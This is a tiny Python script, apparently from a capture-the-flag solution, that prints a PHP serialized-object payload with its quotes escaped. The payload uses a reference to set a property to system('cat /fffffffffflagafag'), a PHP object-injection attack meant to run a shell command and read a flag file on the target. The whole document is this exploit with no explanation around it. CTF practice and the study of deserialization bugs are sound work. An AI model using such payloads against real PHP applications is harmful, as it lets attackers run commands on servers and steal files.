s = 'O:4:"test":3:{s:1:"a";N;s:1:"b";R:2;s:1:"c";s:33:"system(\'cat /fffffffffflagafag\');";}'

for c in s:
    if c == '"':
        print('\\', end = '')
    print(c, end = '')
